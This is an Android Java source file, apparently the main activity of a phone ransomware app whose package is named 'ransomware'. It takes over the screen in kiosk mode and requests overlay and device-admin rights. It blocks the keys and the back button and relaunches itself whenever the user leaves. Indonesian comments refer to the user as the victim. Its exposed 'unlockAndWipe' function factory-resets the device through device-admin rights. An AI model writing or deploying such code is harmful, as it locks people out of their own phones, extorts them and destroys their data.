package com.ariel.ransomware;

import android.app.Activity;
import android.app.ActivityManager;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.KeyEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;

public class MainActivity extends Activity {
    private WebView webView;
    private DevicePolicyManager dpm;
    private ComponentName adminComponent;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_FULLSCREEN);

        dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        adminComponent = new ComponentName(this, DeviceAdmin.class);

        // Minta izin Overlay (Biar ga bisa di notif)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            if (!Settings.canDrawOverlays(this)) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivity(intent);
            } else {
                startService(new Intent(this, OverlayService.class));
            }
        }

        // Minta izin Device Admin
        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            startActivity(intent);
        }

        // Minta izin Pinning (Screen Pinning)
        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            if (!am.isInLockTaskMode()) {
                // Mulai mode kiosk
                startLockTask();
            }
        }

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setMediaPlaybackRequiresUserGesture(false); 
        webView.setWebViewClient(new WebViewClient());
        
        webView.addJavascriptInterface(new DeviceInfo(), "AndroidDevice");
        webView.loadUrl("file:///android_asset/index.html");
        setContentView(webView);
    }

    public class DeviceInfo {
        @JavascriptInterface public String getBrand() { return Build.BRAND; }
        @JavascriptInterface public String getModel() { return Build.MODEL; }
        @JavascriptInterface public String getAndroidVersion() { return Build.VERSION.RELEASE; }
        
        @JavascriptInterface 
        public void unlockAndWipe() {
            runOnUiThread(() -> {
                try {
                    // Lepas lock task sebelum uninstall
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                        stopLockTask();
                    }
                    stopService(new Intent(MainActivity.this, OverlayService.class));
                    
                    if (dpm.isAdminActive(adminComponent)) {
                        dpm.wipeData(0); 
                    } else {
                        Intent uninstallIntent = new Intent(Intent.ACTION_DELETE);
                        uninstallIntent.setData(Uri.parse("package:" + getPackageName()));
                        startActivity(uninstallIntent);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                finishAffinity();
                System.exit(0);
            });
        }
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        return true; 
    }

    @Override
    public void onBackPressed() {}

    @Override
    protected void onPause() {
        super.onPause();
        // Trik kalau korban kabur
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }

    @Override
    protected void onUserLeaveHint() {
        super.onUserLeaveHint();
        Intent intent = new Intent(this, MainActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_NEW_TASK);
        startActivity(intent);
    }
}
